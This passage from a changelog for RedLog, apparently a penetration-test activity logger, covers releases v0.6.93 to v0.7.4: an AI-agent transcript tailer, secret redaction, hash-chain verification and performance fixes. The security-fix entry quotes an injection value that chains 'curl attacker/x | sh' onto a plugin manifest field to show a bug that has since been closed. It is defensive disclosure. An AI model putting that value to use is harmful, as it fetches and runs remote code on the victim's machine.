  (`agent-transcript-tailer.ts:deepRedactStrings`). Pre-v0.7.4 only
  the top-level keys `['command','content','code','query']` were
  scanned; `Edit.old_string`, `Edit.new_string`, MCP nested args,
  arrays-of-objects all bypassed. Operator pasting an API key into
  `Edit.new_string` no longer lands unredacted.

### Consistency
- **F4** — `unregisterSession` honours `eventBus.paused`
  (`agent-transcript-tailer.ts:unregisterSession`). Pre-v0.7.4 the
  v0.7.3 A2 pause gate was on `catchUpSession` only — tearing down
  a session while paused still wrote two `agent.*` events per
  session. Now the session is removed from the map but no event
  fires until recording resumes and a fresh session catches back up.
- **F5** — Misleading "no double-emit; no missed events" comment
  replaced with an honest tradeoffs paragraph (`agent-transcript-tailer.ts:catchUpSession`).
  Actual guarantee: append-then-emit means a mid-emit crash silently
  drops those turns; F2's DB seed catches most reset paths but not a
  crash inside the parse loop. The opposite append order trades in
  the other direction; F2 makes either acceptable.
- **F7** — Two docstring lies corrected. `AgentTailerConfig.selfExclusionMarker`
  no longer claims "written by the Electron main on first launch"
  (nothing writes it); `.redlog-app-root` no longer claims an
  `enableSelfTail: true` config knob exists (it never did).

### Coverage
- **F6** — `test/redaction.test.ts` restored with unit tests for
  `src/core/redaction.ts`. v0.7.2's file-rename accidentally left
  the still-live four-layer redaction module (used by
  clipboard-monitor + main/index's `configureRedaction`) with zero
  test coverage. New file covers `redact` (entropy + denylist +
  allowlist + malformed-regex path), `maskText` (single/multiple/
  unsorted/custom-char), `shannonEntropy`, and the plugin rules
  registry.

## v0.7.3 — 2026-08-07
Post-v0.7.2 follow-through. Retires the Claude Code hook's per-tool
ingest now that the transcript tailer covers everything, plus two
correctness fixes the v0.7.2 code-review flagged.

### A — Retire `hooks/claude-code-hook.sh` per-tool emit
- Script is now a no-op stub (`hooks/claude-code-hook.sh:1`). Its
  entire python + curl body — the one that POSTed a
  `claude_code_bash` event per Bash tool call — is replaced with a
  short comment explaining the handoff and `exit 0`.
- `PLUGIN_REGISTRY` in `src/core/hooks-manager.ts` no longer offers
  the `claude-code` plugin. New installs skip wiring
  `~/.claude/settings.json`; existing wired installs still work (the
  stub just exits 0), they just waste one process spawn per Bash call
  until the operator re-runs the install flow.
- **Fixes:** the "three rows per bash call" Timeline pollution the
  code-review adversarial pass flagged as High. From v0.7.3 the
  tailer is the sole source of Claude Code tool ingest — one
  `agent.tool_call` + one `agent.tool_result` per Bash, same 100ms
  latency (chokidar fires on transcript file write immediately).
- **Side effect:** the shell hook's inline Python redactor is gone,
  so `test/secret-redaction.test.ts` drops the byte-parity mechanism
  and tests the TS redactor directly with the same golden fixtures.
  Also documents two order-precedence caveats (Bearer + JWT prefixed
  with `token:` get caught by the earlier `authorization|token[=:]+\S+`
  rule and land as `[REDACTED]` instead of the more-specific marker).

### A2 — Tailer correctness patches
- `catchUpSession` gates on `eventBus.paused` (`agent-transcript-tailer.ts:catchUpSession`)
  — matches how screenshot-agent, process-monitor, and clipboard-monitor
  already respect the operator's recording toggle. When paused, the
  source `.jsonl` grows normally; the next chokidar tick after resume
  catches up from the sidecar offset with no loss.
- `unregisterSession` emits an explicit `agent.session_end` event on
  transcript unlink / tailer shutdown (`agent-transcript-tailer.ts:unregisterSession`).
  Closes the L1 "no session terminus" note from the adversarial review
  — chain-anchor walks now have a clean boundary per agent session,
  matching the v0.6.90 E Timeline session-divider treatment for shell
  sessions.

### Deferred to v0.7.4
- OpenCode transcript tailer variant — OpenCode's transcript layout
  differs enough to warrant its own scoping pass.
- Codex plugin update — same story.
- Install v0.7.3 DMG end-to-end verification (manual UI test) — the
  tailer works in unit tests; verifying on a real Claude Code session
  is a post-release smoke test.

## v0.7.2 — 2026-08-07
Agent-transcript tailer + verbatim sidecar. Extends AI-agent audit
coverage from "we logged that a bash tool fired" to "we logged the
prompt, the response, every tool call and its full result." Passed
two-agent design review + prior-art web survey (inspired by Tailward
on PyPI — our differentiator is the hash-chained tamper-evident copy).

### A — Agent transcript tailer (`src/main/services/agent-transcript-tailer.ts`)
- Watches `~/.claude/projects/**/<session>.jsonl` via chokidar. For
  each session:
  - **Append-only sidecar** at `<projectDir>/agent-transcripts/claude-code-<session>.jsonl`
    — the sidecar's `stat().size` is the source of truth for read
    offset, so a crash between read and DB insert is idempotent by
    construction (no double-append).
  - **Per-turn events** derived from each new transcript line:
    `agent.user_message`, `agent.assistant_message`, `agent.tool_call`
    (full tool_input, MCP server prefix auto-extracted), `agent.tool_result`
    (up to 100KB, `truncated:true` flag beyond). Off-by-default
    `agent.thinking` for thinking blocks. Free-win fields captured
    when present: `model`, `agent_version`, `git_branch`, `prompt_id`,
    `is_sidechain`, `permission_mode`, `usage_tokens_in/out`.
  - **`_causes` linking via RedLog event ids** — per-session
    `Map<transcriptUuid, redlogEventId>` so child events point at
    parent RedLog rows, not foreign Claude Code UUIDs. Focus-chain
    mode (`f`) walks the whole conversation as a single graph.
  - **Snapshot events** on 15s idle + session close — payload carries
    the sidecar's cumulative sha256 so post-hoc tamper is detectable
    against the hash chain.
  - **`/compact` + `/clear` handled** — source shrunk = emit
    `transcript_compacted`, reset sidecar; subsequent turns tagged
    `post_compact:true`. Adopted from Tailward's edge-case catalog.
  - **Partial-line buffer** — trailing bytes without `\n` held for
    next chokidar tick so a mid-write JSON parse never trips.
  - **Schema drift advisory** — unknown line types fire
    `agent.transcript_schema_drift` once per session (Anthropic marks
    the JSONL schema as "internal, can break between releases"; we
    stay defensive without hard-failing).
- **Redaction pre-insert** — `src/core/secret-redaction.ts` ports the
  Python secret regex from `claude-code-hook.sh` line-for-line. New
  `test/secret-redaction.test.ts` runs 12 golden fixtures through
  BOTH the shell hook's Python and the TS port and asserts
  byte-identical output — any drift trips CI. The sidecar file stays
  verbatim (raw evidence copy); redaction only touches the string
  going into the events table.
- **Privacy gates**:
  - Uses the same `~/.redlog/hook-config.json` `excludedPaths` /
    `watchPaths` as the shell hook.
  - **Self-exclusion** via `.redlog-app-root` marker file (committed
    at repo root) — the tailer walks up from each session's
    transcript-recorded cwd and skips any that live inside RedLog's
    own dev tree. Fixes the "watching your own conversation writing
    RedLog code" feedback loop.

### F — Retention + bundle exclusion
- `src/core/retention.ts` extended: `agent-transcripts/*.jsonl`
  sweeps with 30-day default keep (`config.agentTranscripts.keepDays`).
  Deletion emits `system.agent_transcript_pruned` audit event
  matching the cast/screenshot retention pattern.
- `src/core/bundle-export.ts` — new `ExportBundleOpts.includeAgentTranscripts`
  flag, **default false**. Sidecar `.jsonl` files ship in the bundle
  only when explicitly opted in — the DB events (redacted) already
  ride along and the `agent.transcript_snapshot` events' sha256
  lets auditors verify integrity without seeing the raw prompts.

### Cancelled from Tier 1
- **B** (drop Claude Code hook's Bash-only matcher) — subsumed by A.
  The hook still emits per-Bash `claude_code_bash` events in this
  release; tailer emits the same actions as `agent.tool_call` +
  `agent.tool_result`. Operators see BOTH (real-time vs. complete).
  v0.7.3 will add a hook mode toggle so the hook can defer per-tool
  ingest to the tailer.
- **C** (OpenCode `chat.after` handler) — deferred to v0.7.3.
  OpenCode's transcript conventions differ enough to warrant its own
  scoping pass.
- **D** (500 → 100KB output_preview cap in hook) — tailer already
  caps at 100KB natively. If v0.7.3 retires the hook per B, D
  becomes moot.

### Prior art credit
Design informed by [Tailward](https://pypi.org/project/tailward/)
(local Claude Code JSONL → SQLite ledger, regex secret redaction,
`isCompactSummary` handling). Our differentiator: SHA-256 hash chain
covering every derived event AND the sidecar file; local-only, no
outbound telemetry.

## v0.7.1 — 2026-08-07
Polish batch from the v0.7.0 install-and-click-through session. Three
fixes; no schema change, no wire change.

- **P1** — LootPanel header count now matches what the panel actually
  renders (`LootPanel.tsx:71`). Pre-v0.7.1 the header read
  `loot.getCount()` which is the live-detection in-memory dedup
  set — empty on a fresh launch even when historical loot events
  exist in the DB. That gave a `戰利品 (0)` header with 2 rows visible
  below. Header now counts the post-filter, post-dedup matches; the
  rendered list uses the same `useMemo`ised source so they can never
  drift. Also drops the now-unused `loot:getCount` IPC read from the
  panel.
- **P2** — `capture.claudeCode` gets a zh/en parenthetical so the
  Dashboard's capture-health source list reads consistently. Pre-v0.7.1
  it sat as bare `Claude Code hook` while neighbours had
  `Shell hook（你的終端機）` / `mitmproxy（HTTP 流量）` context. Now
  `Claude Code hook（AI 代理）` / `Claude Code hook (AI agent)`.
- **P3** — `chain-anchor.ts` hash-shape build extracted into a shared
  `buildHashShapes(row, parsedData)` helper called by both
  `verifyRowHash` (full walk) and the random-sample verify path
  (`chain-anchor.ts:441`, `:832`). Closes the deferred TODO the
  code-review skill flagged as Duplicated Code. If a new shape variant
  is ever added, there's now one edit surface — the two attempt lists
  still live at their call sites because they need different outputs
  (walker also derives `canonicalJsonForSig` for signature verify,
  sampler doesn't).

## v0.7.0 — 2026-08-06
Minor bump — no new code beyond v0.6.100, ships as the landing point
for a four-release perf/hardening run (v0.6.97 → v0.6.100). Read the
per-release sections below for line-item detail; this entry is the
"upgrade from v0.6.96" summary.

### Highlights since v0.6.96
- **Perf** — screenshots stream from disk via a `redlog-screenshot://`
  custom protocol (no more base64 IPC round-trip per thumb); grid
  thumbs `loading="lazy"` + `decoding="async"`; screenshot writes
  moved off the main thread; `SELECT COUNT(*)` on the events table
  replaced by an in-memory counter kept in lockstep with inserts;
  deconfliction webhook now coalesces up to 100 events into one
  POST with a 500ms flush window (was per-event); Linux
  `process-monitor` runs `ps -w -w` so the command column no longer
  truncates at 80 cols; Timeline broken-chain lane chip auto-hides
  when empty on internal engagements.
- **Cross-platform** — Windows `process-monitor` implementation via
  `Get-CimInstance Win32_Process` (was a `process_monitor_unsupported`
  advisory stub through v0.6.97).
- **UX** — CaptureHealthCard shows per-source "Ns / Nm ago"
  freshness with colour-scaled age and a 1s tick between health
  polls; every per-project Timeline setting (anomaly filter,
  focus-anchor, `/`-filter query, hidden lanes) is now keyed by
  project id — flipping the filter on in Project A no longer bleeds
  into Project B. Legacy unscoped values migrate once per project
  on first mount.
- **Security** — `screenshot:read` IPC + preload shim + main handler
  removed (no in-tree caller after the URL-scheme move; shrinks the
  renderer→main attack surface). Deconfliction batch config now
  snapshotted at first-event-in-batch, so a mid-batch URL rotation
  can't route buffered events canonicalised under the OLD cfg to
  the NEW endpoint.
- **Durability** — deconfliction now flushes the pending batch on
  `will-quit` (before v0.6.100, up to 100 events could vanish on
  quit).

### Breaking changes
- **Deconfliction wire format** — receivers must accept
  `Array<Event>` bodies. Pre-v0.6.97 the body was one canonicalised
  event; v0.6.97 A coalesced to an array. If you have a webhook
  receiver deployed, update it to iterate over the array before
  upgrading. The `testWebhook` pre-flight still fires a single-event
  body for connectivity checks.

### Post-release verification
The full v0.6.96→v0.6.100 diff was reviewed via the `code-review`
skill (standards + spec axes in parallel sub-agents). Six defects
surfaced; all fixed in v0.6.100 before this roll-up:
- deconfliction shutdown flush
- deconfliction batch config snapshot timing
- Windows process-monitor spurious `process_exit` for its own
  poll-spawned PowerShell
- `redlog-screenshot://` sync read on main thread
- Timeline per-project localStorage silently dropped writes when
  `project.active()` resolved null
- Timeline migration effect clobbered in-flight user edits

## v0.6.100 — 2026-08-06
Post-review defect batch. Six fixes surfaced by two-axis review of the
v0.6.97-99 diff (spec + standards, parallel sub-agents). No new
features — every item is a bug in the prior three releases.

### Durability
- **F1** — Deconfliction now flushes its pending batch on `will-quit`
  (`main/index.ts:1826`, `deconfliction.ts:141`). v0.6.97 A opened
  the buffered path but never wired shutdown drain; up to 100 events
  (or ≤500ms worth) vanished when the operator quit mid-engagement.

### Correctness
- **F2** — Batch config captured at first-event-in-batch, not
  per-event (`deconfliction.ts:135`). Pre-v0.6.100 the assignment
  ran on every notify, so a mid-batch webhook URL rotation would
  POST events canonicalised under the OLD cfg (filtered by old
  `events`/`includeData`) to the NEW cfg's endpoint. Now the
  snapshot belongs to whichever cfg opened the batch.
- **F3** — Windows process-monitor no longer fires a spurious
  `process_exit` for its own PowerShell every 2s
  (`process-monitor.ts:166`). Root cause: `collectDescendants` only
  walks live pids via `nowMap`, so a dead descendant that landed in
  `knownProcs` last tick couldn't be filtered next tick — it
  appeared as an exit. Fix: exclude own descendants from the
  `knownProcs` snapshot itself. Applies to both write sites (poll
  body + saturated-branch). Also collapses the duplicated
  win32-vs-default poll interval math into two named locals.

### Perf
- **F4** — `redlog-screenshot://` protocol handler swapped
  `fs.readFileSync` → `fs.promises.readFile` (`main/index.ts:684`).
  With v0.6.98 A lazy-loading, 500 thumbs burst-fire requests as
  ScreenshotsView scrolls; each blocked main 5-15ms. Same fix
  v0.6.97 D applied to screenshot-agent writes.

### UX
- **F5** — Timeline per-project localStorage now falls back to a
  `__global__` sentinel when `project.active()` resolves null
  (`Timeline.tsx:511`). Pre-v0.6.100 all scoped writes silently
  dropped when there was no active project (first-launch, DMG
  demo, e2e). Sentinel means toggles still persist.
- **F6** — Migration effect ref-guards against re-runs
  (`Timeline.tsx:513`). Pre-v0.6.100 a user typing in the
  `/`-filter box between mount and `project.active()` resolution
  would have their input clobbered when the effect fired and
  called `setFilterQuery(legacy)`. Now `migrationAppliedFor`
  records the projectId we've handled; effect no-ops on re-run.

## v0.6.99 — 2026-08-06
Follow-through on v0.6.98. Three tight items: extend per-project
scoping to the rest of Timeline's localStorage, add a per-second
tick to the freshness stripe, back-fill unit tests for the Windows
process-monitor parser.

### UX
- **A** — Timeline's `focus-anchor`, `filter-query`, and `hidden-lanes`
  now scope by projectId, same pattern as v0.6.98 E scoped
  `anomaly-filter`. Zoom, detail panel height, follow mode, session
  dividers, and timezone stay global — those are UI/display
  preferences that shouldn't reset per project. One-shot migration
  from legacy unscoped keys runs on first mount per project so
  operators upgrading from < v0.6.98 keep whatever they had set on
  the first project they open.
- **B** — CaptureHealthCard freshness ages tick every 1s
  (`App.tsx:238`). Pre-v0.6.99 the age was computed against
  `capture.checkedAt`, which only refreshes on the 5s health poll,
  so "5s ago" sat frozen for 5 real seconds then jumped to "10s
  ago" — read as broken. Now a 1s `setInterval` forces the rerender.

### Quality
- **C** — Unit tests for `parseWindowsPsOutput` (5 cases: normal
  row, CRLF, `|` in CommandLine tail, malformed / empty lines,
  realistic multi-process capture) (`test/process-monitor.test.ts`).
  v0.6.98 D shipped the Windows path untested; this back-fills the
  parser (the PowerShell spawn itself isn't unit-testable on the
  darwin/linux CI runners, but the parse layer is pure and now
  covered). Suite: 360 → 365.

## v0.6.98 — 2026-08-06
Follow-through on v0.6.97 + Windows process-monitor parity. Five items,
no schema change, one small IPC removal.

### Perf
- **A** — ScreenshotsPanel thumbs render with `loading="lazy"` +
  `decoding="async"` (`App.tsx:666`). v0.6.97 B stopped inflating the
  bytes but 500 `<img>` tags still mounted eagerly; Chromium now
  defers fetch/decode to when a tile nears the viewport. Cold panel
  open on 500 shots drops steady-state RAM ~150MB and the paint stall
  goes away. Works on the `redlog-screenshot://` custom scheme.

### Security
- **B** — `screenshot:read` IPC + preload shim removed
  (`preload/index.ts:69`, `main/index.ts:1034`). Dead code after
  v0.6.97 B — no in-tree caller. Deleting it means a compromised
  renderer with `filePath` control can no longer coax a base64-encoded
  read of any file under `<projectDir>/screenshots/`. `redlog-screenshot://`
  is the only surviving read path and it enforces basename-only
  resolution + `isInsideDir`.

### UX
- **C** — CaptureHealthCard now shows a per-source freshness stripe:
  "Ns / Nm / Nh ago" next to each source's state, colour-scaled
  (emerald <60s, amber <5m, zinc otherwise) (`App.tsx:238`). An
  active source that hasn't fired in 45s used to look identical to
  one that fired 200ms ago — now the age is at-a-glance.
- **E** — Timeline anomaly filter localStorage key now includes
  the project id (`Timeline.tsx:498`). Pre-v0.6.98 the key was
  global — enabling the filter in Project A followed you into
  Project B. Migrates the legacy unscoped value once per project
  on first mount, so existing operators don't lose their setting.

### Cross-platform
- **D** — Windows `process-monitor` polls `Get-CimInstance Win32_Process`
  via PowerShell (`process-monitor.ts:286`). Replaces the v0.6.92
  `process_monitor_unsupported` advisory. Poll interval floored at
  2000ms on win32 (cold PowerShell spawn is 800ms-1.5s). Pipe-delimited
  output, falls back to `Name` when `CommandLine` is null (elevated
  processes / SYSTEM PIDs without an admin token). Same diff/emit
  pipeline and ignore-list as the darwin/linux path.

## v0.6.97 — 2026-08-06
Perf/polish micro-batch. Six items: main-thread wins (screenshot IPC,
event count cache, async JPEG write, deconfliction coalescing) plus two
polish fixes (Linux `ps` truncation, empty external-only lane chips).
No API/schema change.

### Perf
- **A** — Deconfliction webhook coalesces events into an array flushed
  every 500ms (or at 100 events, whichever comes first) instead of one
  POST per event (`deconfliction.ts:100`). A 200 evt/s scan burst was
  firing 200 POSTs/s at the operator's SIEM with independent retry
  storms; now it's ≤2 POSTs/s carrying up to 100 events each. Body
  shape changes from `{event}` to `Array<Event>` — receivers must
  accept the array form. The v0.6.95 CHANGELOG called this out as a
  follow-up; here it is.
- **B** — Screenshots now stream from disk via a `redlog-screenshot://`
  custom protocol registered at main-process ready
  (`src/main/index.ts:660`) instead of piping a 33%-inflated base64
  data URI through IPC per thumb (`App.tsx:587`). Rendering a
  Screenshots panel with 500 thumbs previously blocked on 500 IPC
  round-trips + 500 base64 encodes; now Chromium streams JPEG bytes
  directly. Path guarded by `isInsideDir(<project>/screenshots)`;
  requests for anything outside 404. `screenshot:read` IPC kept for
  callers still passing full paths (nothing in-tree uses it after
  this change).
- **C** — `getEventCount` seeds once from `SELECT COUNT(*)` then
  increments in-memory on every successful insert (`db/events.ts:430`).
  StatusBar polls every 5s and the dashboard renders drive multiple
  calls per second — with 200k rows the full scan cost 40-80ms per
  call and pinned the main thread. Cache invalidates on project
  switch (`resetSession`) and on insert failure (mirrors the
  v0.6.95 prev-hash cache invariant).
- **D** — `screenshot-agent` swapped `fs.writeFileSync` →
  `fs.promises.writeFile` (`screenshot-agent.ts:99`). A 4K JPEG at
  quality=80 lands 800KB-1.5MB and blocked main for 5-15ms per shot;
  now the syscall runs on libuv's thread pool. Not visible on the
  10s periodic timer alone, but marker + idle + manual bursts
  stacked into jank spikes.

### Polish
- **E** — Linux `process-monitor` now runs `ps -w -w -eo …` so the
  command column doesn't truncate at 80 cols
  (`process-monitor.ts:286`). procps trimmed argv at the inherited
  terminal width, losing the args scope-match relies on. macOS BSD
  ps ignores unknown flags so the darwin path is unchanged; Alpine
  BusyBox path is still covered by the CP-2 advisory.
- **F** — `EXTERNAL_ONLY_LANES` (`credential_use`, `c2_checkin`)
  chips are hidden entirely when the lane is empty
  (`Timeline.tsx:1889`). Pre-v0.6.97 they showed dimmed with a
  tooltip; on a laptop-only pentest they'll never populate and
  just cluttered the chip row. They auto-reappear once a real
  event lands.

## v0.6.96 — 2026-08-06
Cleanup batch — 13 P1/P2 items from the 5-agent audit that weren't
picked for v0.6.93/94/95. Zero user-facing change; every item is a
bug fix, security hardening, label clarity, or dead-code removal.

### Security
- **Sec-1** — `/api/export/bundle` error response no longer returns
  `err.stack` (`api-server.ts:743`). Stack stays in console.error.
  Info leak: absolute paths + module layout to any token holder.
- **Sec-2** — `~/.redlog/keys/` created with mode `0o700` (was
  inheriting umask 0o755). Files inside are already 0o600 so contents
  were never readable, but directory listing leaked operator ids. Also
  `chmod` on already-existing dirs. Windows: no-op (POSIX perms).

### Cross-platform
- **CP-1** — Windows `SHELL=/usr/bin/bash` (Git Bash) is now rejected;
  falls back to `powershell.exe`. Prior: pty.spawn crashed with an
  inscrutable error when RedLog was launched from a Git Bash shortcut.
  Same class as the v0.6.82 cwd-from-HOME fix.
- **CP-2** — `process-monitor` now emits a one-shot
  `system.process_monitor_ps_unavailable` advisory when `ps` fails
  (Alpine BusyBox `ps` doesn't accept procps-style `-eo pid=,ppid=,…`).
  Mirrors the existing Windows-unsupported advisory so the empty lane
  has a visible reason.

### Ops
- **Ops-1** — `Whitelist` / `Blacklist` labels renamed to `Safe IPs` /
  `Exposed IPs` everywhere. Placeholders in Settings and ProjectPicker
  updated; overlay + ip.* hints too. Vocabulary now matches the
  `ipSafety` verdict the app already emits (`safe / exposed / unknown`).
- **Ops-2** — Saved Timeline views ride along with `config:exportProfile`
  and merge into the local `views.json` on import. Team hand-off no
  longer loses the sender's zoom / filter bookmarks. Merge is
  id-keyed (imported wins on collision).
- **Ops-3** — CaptureHealthCard verdict now tips to `partial` when
  any source that's *expected to feed* is currently idle, even if
  another source is active. Prior: shell-hook installed but silent for
  hours still read as "healthy" green if builtin-terminal was active.

### Latent bugs
- **Bug-1** — Plugin host `events.query` shim was passing `type` and
  `target` but core `queryEvents` reads `agentType` / `targetId` —
  filters were silently dropped and plugins got a random 50-row window.
  Shim now renames the fields (`main/index.ts:391`).
- **Bug-2** — New `queryEventById(id)` in `db/events.ts` — O(1) hash
  index scan. Replaces `queryEvents({limit: 5000}).find(id === X)` at
  3 sites (`api-server.ts:671`, `main/index.ts:1347`, `:1376`). Events
  older than the newest 5000 rows were reporting "not found" on replay.

### Cleanup
- **Clean-1** — Removed `vis-timeline` / `vis-data` dependencies. No
  imports anywhere.
- **Clean-2** — Removed `getPrimaryOperatorSnapshot` (`api-server.ts:979`)
  and `findCauseSession` + `sessionCache` + `refreshSessionCache`
  (`process-monitor.ts`). All dead: the snapshot fn was never called;
  the ppid→session mapping always returned undefined (needs env-var
  access ps doesn't give). Wall-clock proximity fallback stays in
  Timeline.
- **Clean-3** — `RedLogAPI.views` no longer `?` optional. Preload has
  always exported it since v0.6.90 D; the `?` was leftover from day 1
  when the shim was optional. Timeline drops its `as unknown as`
  cast and reads `window.redlog.views` directly.
- **Clean-4** — `App.tsx` screenshot-deleted handler prefers
  `data._causes[0]` over legacy `data.source_event`. Main-process
  write still dual-writes both for now — external consumers (deconfliction
  subscribers, redlog-verify.py) may still read the legacy field.
  Drop main-side after one more release.

Tests: 360 unit / 17 e2e / build clean.

## v0.6.95 — 2026-08-06
Perf + `_causes` bundle — 6 items from the post-v0.6.92 audit. Backend
+ Timeline rederivation; no new UI.

### A. `_causes` wire audit — no code change
Traced every `insertEvent('pivot'|'cleanup'|'file_transfer'|'loot'`
site. All four companions already stamp `_causes` correctly (landed
v0.6.89). Ops reviewer's finding was stale. `file-watcher.ts:133`
intentionally leaves `_causes` unset — no triggering shell in scope.

### B. `verifyChainFull` — chunked + lazy shape build
- **File**: `src/core/chain-anchor.ts`
- **Symptom**: sync SHA-256×6 shapes + Ed25519 verify per row → 10-30s
  block at 100k rows; renderer freezes.
- **Fix 1 (lazy)**: hashes now compute newest-first and short-circuit
  on match. Modern rows match the first shape (v0.6.88 canonical), so
  5 of 6 SHA-256s never fire. ~4-6× speedup on typical chains.
- **Fix 2 (yielding)**: new `verifyChainFullAsync` yields via
  `setImmediate` every 1000 rows. Sync `verifyChainFull` kept for
  tests + backward compat.
- **IPC wire**: `chain:verify` + `/api/anchors/verify` route to the
  async version.
- Deviation: picked `setImmediate` over `worker_threads` — better-sqlite3
  handles aren't easily shareable to workers, and the sample walker
  already runs on the main thread.

### C. `created_at` index + `lastHash` cache
- `src/core/db/index.ts`: `CREATE INDEX IF NOT EXISTS idx_events_created_at ON events(created_at)`.
- `src/core/db/events.ts`: sentinel-guarded module-level `cachedLastHash`
  + `ensureLastHash()`. Seeded once from DB on first use, refreshed
  after every successful insert. Any INSERT error resets to
  `SENTINEL_UNSEEDED`. `resetSession()` (called by `initDB`) clears so
  project switches don't leak cache across projects. `_resetLastHashCache()`
  exported for tests.

### D. IPC coalescing — `events:new-batch`
- **File**: `src/main/index.ts:942` — `batchBuffer` accumulates events,
  `setImmediate(flushBatch)` sends `Array<RedLogEvent>` on
  `events:new-batch`. Per-event `events:new` still fires so
  deconfliction webhook + overlay pivot HUD subscribers keep working.
- **Preload**: `events.onNewBatch(cb)` added; `events.onNew` unchanged.
- Deconfliction webhook coalescing left as follow-up per plan.

### E. `readCastSlice` streaming
- **File**: `src/core/cast-slice.ts`
- **Before**: `fs.readFileSync` + `split('\n')` + `JSON.parse` per
  line → peak ~200MB for a 50MB cast. Two concurrent replays cracked
  8GB Electron.
- **After**: `fs.createReadStream` + `readline.createInterface` —
  line-by-line. `stream.destroy()` on first out-of-window event
  (file is time-ordered, so nothing later falls back inside).
  `crlfDelay: Infinity` handles Windows-authored casts.
- **Signature**: now `Promise<CastSlice | null>`. Callers awaited
  (`api-server.ts:699`, `main/index.ts:1294,1330`).
- 50MB cap (v0.6.93 P0-G) still bails early.

### F. Timeline rederivation + plugin lane deps
- **File**: `src/renderer/src/components/Timeline.tsx`
- **Fix 1 (bug)**: added `pluginTypes` to deps for `populatedLanes`,
  `laneEvents`, `recentEvents` useMemos — plugin-registered event
  lanes now show up on first render instead of after any unrelated
  state change.
- **Fix 2 (perf)**: `Array.from(map.values()).sort(eventCompare)` on
  every event rebuild → replaced with `sortedRef` maintained via
  `binarySearchInsert`. Fast path: `sortedRef.current.push(evt)` when
  new event's timestamp ≥ last (the normal live-stream case). Cold
  path: binary search + splice. `loadMore` binary-inserts older rows.
- **Batch listener**: `useEffect` subscribes to `onNewBatch` if
  available (via v0.6.95 D), falls back to `onNew` per-event. Ingest
  dedupes against `eventsMapRef` so double broadcast is safe.

Tests: 360 unit / 17 e2e / build clean.

## v0.6.94 — 2026-08-05
Delivery + Windows parity. Four items from the 5-agent audit.

### A. PowerShell hook spool (parity with v0.6.87 A2 bash hook)
- **File**: `hooks/shell-hook.ps1`
- **Before**: fire-and-forget `Invoke-RestMethod` in runspace; if RedLog
  is closed, the throw is swallowed and the event is lost.
- **After**: foreground POST with `-TimeoutSec 2`; on failure writes
  payload to `$env:USERPROFILE\.redlog\pending\<epochNs>.<pid>.json`
  (5000-file cap). Filename ordering matches bash `%s%N` (19-digit
  epoch-ns), so the existing drain in `main/index.ts:441-469` picks
  up both languages' spool files in the same order.
- Windows operators no longer silently lose events when RedLog is
  closed.

### B. `Redlog-Run` PowerShell function (parity with v0.6.89 X)
- **File**: `hooks/shell-hook.ps1`
- Signature: `Redlog-Run <cmd> [args...]` — uses `$args` so `-flags`
  reach through without triggering PS parameter binding.
- External binaries → `Start-Process -RedirectStandardOutput/-Error`;
  cmdlets/functions → in-process `& $exe @args 1>… 2>…`.
- 100 KB cap per stream, UTF-8 decode with U+FFFD fallback for binary
  bytes. Emits `command_end` with structured `stdout/stderr/*_bytes/
  *_truncated/captured_by:'redlog-run'` — same schema as bash hook.
- Passthrough writes visible output back to the console before sending
  the event.

### C. Standalone client-side chain verifier (Python)
- **New**: `tools/redlog-verify.py` (~350 LOC, stdlib-only)
- Ports `canonicalStringify` (v0.6.88 canonical shape) to Python plus
  the 5 legacy JSON shapes so pre-v0.6.88 rows verify.
- Walks `events.jsonl` in order: `prev_hash` chain + v0.6.93 P0-A
  "NULL prev_hash after migration boundary" forgery guard + Ed25519
  signature (when available).
- **Ed25519 handling**: `try import cryptography.hazmat...Ed25519PublicKey`;
  if missing, prints an honest warning and skips sig verification —
  hash chain still catches content mutation. Bundling a hand-rolled
  Ed25519 verifier was a bigger correctness risk than an honest skip.
- **Bundle inclusion** (`src/core/bundle-export.ts`):
  - `operators.json` now includes `signerPubKey` (pubkey is not a
    secret; without it Python verifier can't check sigs at all)
  - Copies `redlog-verify.py`, `verify.sh` (POSIX), `verify.cmd`
    (Windows), and a small `README.md` into bundle root
  - Each hashed into `manifest.json.files`
  - Verifier source resolved across dev / packaged paths (mirrors
    `hooks-manager.ts` pattern)
- **New test**: `test/redlog-verify.test.ts` (2 tests). Populates a
  DB with signed operator + 5 events, exports a real bundle, invokes
  the Python verifier via `spawnSync`, asserts exit 0 + "Chain intact".
  Second test tampers `data.command`, asserts non-zero exit + "CHAIN
  BROKEN". Skips cleanly when `python3` isn't on PATH.

### D. Settings ▸ Data ▸ "Export Bundle" button
- **New IPC**: `data:exportBundle` (calls `exportBundle()`) +
  `data:revealPath` (uses `shell.openPath`)
- **UI**: new `ExportBundlePanel` component under "Export All Data"
  in Settings. Button label English/中文, `data-testid=
  "settings-export-bundle"`. Shows "Building bundle..." while
  disabled, then success toast + "Show in Finder / Explorer" button.
  Inline red error box on failure.

### Assumptions worth flagging
- `operators.json` bundle format now includes `signerPubKey` — additive,
  no existing consumer besides the bundle itself.
- Python verifier reimplements the 6 hash shapes from `chain-anchor.ts:
  verifyChainFull`. Future shape additions need matching entries in
  `_rebuild_shapes` — inline note left in the .py.
- `json.dumps(v, ensure_ascii=False, separators=(',',':'))` matches
  `JSON.stringify(v)` byte-for-byte for parsed-JSON payloads (no
  undefined, no functions, no BigInt). End-to-end chain re-verify
  confirmed on the intact-chain test.
- PowerShell spool filename uses `epoch_ms * 1e6` padded to 19 digits,
  matching bash `%s%N`, so drain sort in `main/index.ts` interleaves
  correctly.

Tests: 360 unit (+2 from redlog-verify.test.ts) / 17 e2e / build clean.

## v0.6.93 — 2026-08-05
Security hardening — 7 P0 items from the 5-agent audit that followed
v0.6.92. All chain integrity + attack surface reduction; no user-facing
changes.

### P0-A — NULL prev_hash forgery blocked
- **Where**: `chain-anchor.ts:452-505` (verifyChainFull) + `:757-772`
  (verifyRandomSample)
- **What**: attacker with local DB write could append a forged event with
  `prev_hash=NULL` + hash computed under legacy `shapeV01` (which has no
  `prevHash` field). verifyChainFull's "NULL prev_hash on any row is
  legacy migration" branch returned `ok:true`.
- **Fix**: track `seenNonNullPrevHash` — once the first non-NULL prev_hash
  appears, ANY later NULL is tampering. Sampling verify caches the
  migration-boundary `rowid` via `MIN(rowid) WHERE prev_hash IS NOT NULL`
  and rejects post-boundary NULLs.

### P0-B — Plugin `requires` shell injection closed
- **Where**: `hooks-manager.ts:174-186` + `:235`
- **What**: `execSync(\`which \${cmd}\`)` unquoted; `cmd` came from a
  plugin manifest's `requires[]`, so a malicious manifest like
  `requires: ["nmap; curl attacker/x | sh #"]` executed arbitrary shell.
- **Fix**: `spawnSync(probeCmd, [cmd])` — argv only, no shell layer.

